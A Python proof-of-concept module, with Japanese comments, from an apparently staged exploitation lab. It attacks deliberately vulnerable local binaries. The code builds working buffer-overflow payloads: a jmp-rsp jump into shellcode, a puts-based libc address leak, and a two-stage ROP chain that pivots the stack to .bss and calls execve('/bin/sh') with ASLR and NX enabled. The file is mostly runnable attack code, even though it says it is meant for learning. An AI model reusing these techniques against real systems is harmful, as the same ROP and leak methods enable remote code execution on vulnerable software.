"""exploit_aslr.py の段階。"""
from .common import *  # noqa: F401,F403

from . import marker as stage_marker
# -*- coding: utf-8 -*-
"""
ASLR を有効(/proc/sys/kernel/randomize_va_space = 2)にしたままの攻略 PoC。

対象:
  hello_vuln_aslr : hello.c + gadgets.S を no-pie / execstack でリンク(NX 無効)
  hello_vuln_nx   : さらに NX も有効(-z execstack なし)

hello は「情報リークの口が無い」「引数設定ガジェットがほぼ無い」「scanf(%s) が貧弱」
の三重苦。それでも gadgets.S が供給する固定ガジェットを足がかりに、次の 3 つを実演する:

  突破口 A (既定): NX 無効を突き、固定アドレスの `jmp rsp` でスタック上のシェルコードへ。
                   可変アドレスを一切含めないので ASLR を何度引いても同一ペイロードで成功。

  突破口 B (--leak): puts で libc アドレスをリーク。ASLR 有効のまま毎回成功する。

  突破口 C (--nx): NX も有効な場合の本丸。
      1) puts で libc をリーク
      2) ここで stdio の scanf に頼ると EOF が sticky で 2 段目を読めない。
         そこで「生の read(2) syscall」で fd 0 から 2 段目チェーンを受信する
         (raw fd は EOF が sticky でなく、空白バイト制約も無い)。
      3) rsp を .bss に pivot し、execve("/bin/sh") を直接 syscall で実行
         (system() だと pivot 先の狭いスタックが read-only 領域へ伸びて落ちるため、
          スタックを消費しない execve syscall を使う)。
      → ASLR + NX 両有効のまま対話シェルを取得できる。

学習・検証目的のみ。自分が管理する環境でのみ使用すること。
"""




OFFSET = 264
# 突破口 A 用。空白は ${IFS} で回避し、判定は展開後の "MARKER OK" で見る。
# 以前は echo の引数をマーカー単体にしていたため、題材が入力を echo した出力
# （printf("%s") は NUL までしか出さないので、戻り先アドレスに 0x00 が無いと
# シェルコードまで丸ごと出る）でも判定が満たされ得た。
CMD = f"id;hostname;echo${{IFS}}{stage_marker(2)}${{IFS}}OK"
WHITESPACE = b"\t\n\x0b\x0c\r "                     # scanf(%s) を止めるバイト
# canonical PTY 経由で送る 1 段目で避けるべきバイト(空白 + VEOF=0x04)
PTY_BAD = WHITESPACE + b"\x04"


# ====================================================================
# 突破口 A: 固定 jmp rsp + シェルコード(NX 無効・ASLR 無関係)
# ====================================================================
def pop_shell():
    elf = ELF(binary("hello_vuln_aslr"), checksec=False)
    jmp_rsp = elf.sym["gadget_jmp_rsp"]   # -no-pie ＝ 固定アドレス
    log.info("jmp rsp (fixed) = %#x", jmp_rsp)

    shellcode = asm(shellcraft.execve("/bin/sh", ["/bin/sh", "-c", CMD], 0))
    payload = flat(b"A" * OFFSET, p64(jmp_rsp), shellcode)
    if any(b in WHITESPACE for b in payload):
        log.error("payload に空白バイト")

    io = spawn("hello_vuln_aslr")     # ★ aslr=False を付けない = ASLR 有効のまま
    io.sendline(payload)
    io.shutdown("send")
    out = io.recvall(timeout=3)
    body = out.split(b"\n", 1)[-1].decode(errors="replace").strip()
    # 成否を返す。以前は何も返さず、呼び出し側が None を「成功」と扱っていたため、
    # シェルが取れていなくても PASS し得た（レビューで発見）。
    # 判定は展開後の形（"MARKER OK"）で見る。題材は scanf で読んだ入力をそのまま
    # printf("%s") で返すので、送った文字列がそのまま出ていても一致しない形にしてある。
    if f"{stage_marker(2)} OK" not in out.decode(errors="replace"):
        log.failure(f"期待した出力（{stage_marker(2)} OK）が出ていない")
        return False
    log.success("ASLR 有効のまま起動した /bin/sh の出力:\n%s", body)
    return True


# ====================================================================
# PTY ヘルパ
# ====================================================================
def _set_canonical(fd):
    """特殊文字処理やフロー制御・出力変換を無効化しつつ ICANON は残す
    (Ctrl-D を EOF として使い、scanf ループを抜けるため)。"""
    iflag, oflag, cflag, lflag, isp, osp, cc = termios.tcgetattr(fd)
    iflag &= ~(termios.IXON | termios.IXOFF | termios.ICRNL | termios.INLCR
               | termios.ISTRIP | termios.IGNCR)
    oflag &= ~termios.OPOST   # \n→\r\n 変換を無効化。忘れるとリーク値に 0x0d が混入する。
    lflag &= ~(termios.ECHO | termios.ECHOE | termios.ECHOK | termios.ECHONL
               | termios.ISIG | termios.IEXTEN)
    lflag |= termios.ICANON
    cc = list(cc)
    for k in (termios.VERASE, termios.VKILL, termios.VWERASE, termios.VREPRINT,
              termios.VLNEXT, termios.VINTR, termios.VQUIT, termios.VSUSP):
        cc[k] = b"\x00"
    cc[termios.VEOF] = b"\x04"   # Ctrl-D = EOF
    termios.tcsetattr(fd, termios.TCSANOW, [iflag, oflag, cflag, lflag, isp, osp, cc])




def _do_leak(mfd, elf, libc):
    """1 段目チェーンを送って puts をリークし、libc ベースを返す。失敗時 None。"""
    chain = flat(
        b"A" * OFFSET,
        p64(elf.sym["gadget_pop_rdi"]),
        p64(elf.got["puts"]),     # rdi = &puts(GOT)
        p64(elf.plt["puts"]),     # puts(&puts) → libc 上の puts の実アドレスを出力
        p64(elf.sym["main"]),     # main へ戻る(※ NX 版では read stager に置き換える)
    )
    os.write(mfd, chain + b"\n")
    time.sleep(0.2)
    os.write(mfd, b"\x04")        # EOF → ループ脱出 → チェーン発火
    data = read_for(mfd, 0.6)
    idx = data.find(b"\n")        # エコー行の終端。直後 6 バイトがリーク
    if idx < 0 or len(data) < idx + 7:
        return None
    val = u64(data[idx + 1:idx + 7].ljust(8, b"\x00"))
    base = val - libc.sym["puts"]
    return base if (base & 0xFFF == 0 and base > 0x1000000000) else None


# ====================================================================
# 突破口 B: puts で libc アドレスをリーク(ASLR 有効のまま)
# ====================================================================
def leak_libc():
    elf = ELF(binary("hello_vuln_aslr"), checksec=False)
    libc = elf.libc
    mfd, sfd = pty.openpty()
    _set_canonical(sfd)
    p = subprocess.Popen(["./hello_vuln_aslr"], stdin=sfd, stdout=sfd, stderr=sfd,
                         close_fds=True)
    os.close(sfd)
    base = _do_leak(mfd, elf, libc)
    p.kill()
    if base is None:
        log.error("リークに失敗しました")
        return False
    log.success("libc base   = %#x  (page-aligned: %s)", base, base & 0xFFF == 0)
    log.info("→ system=%#x, /bin/sh=%#x",
             base + libc.sym["system"], base + next(libc.search(b"/bin/sh\x00")))
    return True


# ====================================================================
# 突破口 C: NX + ASLR 両有効のまま対話シェル
# ====================================================================
def pop_shell_nx(retries=12):
    elf = ELF(binary("hello_vuln_nx"), checksec=False)
    # elf.libc はホストの ldd に頼るので、クロスビルドしたバイナリでは解決できない
    # （"Cannot execute ... to get /proc/self/maps"）。ゲストの libc を直接開く。
    libc = ELF(LIBC_PATH, checksec=False)
    g = lambda n: elf.sym[n]

    # 空白を含まない .bss アドレスを選ぶ(canonical PTY で送る 1 段目用)
    bss_base = elf.get_section_by_name(".bss").header.sh_addr
    bss = next(bss_base + o for o in range(0x40, 0x800, 8)
               if not any(b in PTY_BAD for b in p64(bss_base + o)))
    READ_LEN = 0x200

    # 1 段目: puts でリーク → 生 read(0, bss, LEN) で 2 段目を受信 → rsp を bss に pivot
    stage1 = flat(
        b"A" * OFFSET,
        g("gadget_pop_rdi"), elf.got["puts"], elf.plt["puts"],          # leak
        g("gadget_pop_rax"), 0, g("gadget_pop_rdi"), 0,
        g("gadget_pop_rsi"), bss, g("gadget_pop_rdx"), READ_LEN,
        g("gadget_syscall"),                                            # read(0, bss, LEN)
        g("gadget_pop_rsp"), bss,                                       # pivot → 2 段目実行
    )
    if any(b in PTY_BAD for b in stage1):
        log.failure("stage1 に PTY で使えないバイトが含まれます")
        return False

    for attempt in range(retries):
        mfd, sfd = pty.openpty()
        _set_canonical(sfd)
        # バイナリは x64/ にあるので common.binary() で解決する（以前は "./hello_vuln_nx"
        # を直接叩いていて、この経路が一度も走っていなかったため気づかなかった）
        p = subprocess.Popen(argv("hello_vuln_nx"), stdin=sfd, stdout=sfd, stderr=sfd,
                             close_fds=True)

        os.write(mfd, stage1 + b"\n")
        time.sleep(0.15)
        os.write(mfd, b"\x04")                       # EOF → 1 段目発火(leak + read 待ち)
        data = read_for(mfd, 0.6)
        idx = data.find(b"\n")
        if idx < 0 or len(data) < idx + 7:
            p.kill(); os.close(mfd); os.close(sfd); continue
        base = u64(data[idx + 1:idx + 7].ljust(8, b"\x00")) - libc.sym["puts"]
        if base & 0xFFF or base < 0x1000000000:
            p.kill(); os.close(mfd); os.close(sfd); continue

        binsh = base + next(libc.search(b"/bin/sh\x00"))
        # 2 段目: execve("/bin/sh", NULL, NULL) を直接 syscall(スタックを消費しない)
        stage2 = flat(
            g("gadget_pop_rax"), 59, g("gadget_pop_rdi"), binsh,
            g("gadget_pop_rsi"), 0, g("gadget_pop_rdx"), 0, g("gadget_syscall"),
        )
        tty.setraw(sfd)                              # 2 段目は raw で生バイトを read させる
        os.write(mfd, stage2)
        time.sleep(0.3)
        # 空白を ${IFS} にして 1 トークンで送る。シェルが動けば "MARKER OK" に展開されるが、
        # 動かずに題材が入力を echo した場合は "${IFS}" が残るので、echo では判定文字列にならない。
        os.write(mfd, f"id;hostname;echo${{IFS}}{stage_marker(3)}${{IFS}}OK\n".encode())
        time.sleep(0.5)
        out = read_for(mfd, t=0.8)
        p.kill(); os.close(mfd); os.close(sfd)

        if f"{stage_marker(3)} OK".encode() in out or b"uid=" in out:
            log.success("libc base = %#x", base)
            log.success("NX+ASLR 両有効のまま取得した /bin/sh の出力(try %d):\n%s",
                        attempt, out.decode(errors="replace").strip())
            return True
    log.failure("%d 回試行しましたが失敗しました", retries)
    return False


def main():
    ap = argparse.ArgumentParser(description="ASLR 有効のままの hello 攻略 PoC")
    grp = ap.add_mutually_exclusive_group()
    grp.add_argument("--leak", action="store_true", help="突破口 B: puts による libc リーク")
    grp.add_argument("--nx", action="store_true",
                     help="突破口 C: NX+ASLR 両有効のまま対話シェル(hello_vuln_nx)")
    # CLI から呼ばれるので引数は読まない（旧: 直接実行時に --leak/--nx を取っていた）
    args = ap.parse_args([])
    if args.leak:
        return leak_libc()
    if args.nx:
        return pop_shell_nx()
    return pop_shell()


def run() -> bool:
    """段階を実行して成否だけを返す（CLI が RESULT 行を出す）。

    旧スクリプトの `main()` は「成功なら return 0 / 失敗なら return 1」のもの、
    何も返さず print で終わるもの、`sys.exit(0/1)` で終わるものが混在しているので、
    3つとも同じ意味に畳む（None は成功、SystemExit はそのコード）。
    """
    # このモジュールは Lv2（ASLR 単独）の段階。Lv3（NX も有効）は lv03_nx.py が
    # pop_shell_nx() を呼ぶ。以前は run() が main() を parse_args([]) で呼んでいたため
    # --nx が常に False になり、Lv3 が Lv2 の経路を走っていた（NX を実演していない
    # 偽陽性。Lv3 の判定を台帳の marker に締めたときに発覚した）。
    return bool(pop_shell())
